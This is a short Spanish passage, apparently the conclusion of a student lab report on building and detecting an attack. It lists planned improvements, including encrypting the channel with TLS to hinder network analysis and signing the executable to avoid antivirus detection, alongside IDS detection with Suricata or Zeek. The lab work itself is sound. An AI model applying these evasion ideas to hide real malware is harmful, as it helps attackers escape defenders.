Como mejoras para el futuro, nos queda pendiente cifrar el canal con TLS para complicar el análisis de red, firmar el ejecutable para reducir los falsos positivos de los antivirus y profundizar en la detección con herramientas IDS como Suricata o Zeek. En definitiva, creemos que la práctica cubrió por completo su objetivo: montamos el ataque de principio a fin, entendimos dónde deja rastro cada paso y, sobre todo, aprendimos qué mirar para detectarlo a tiempo.
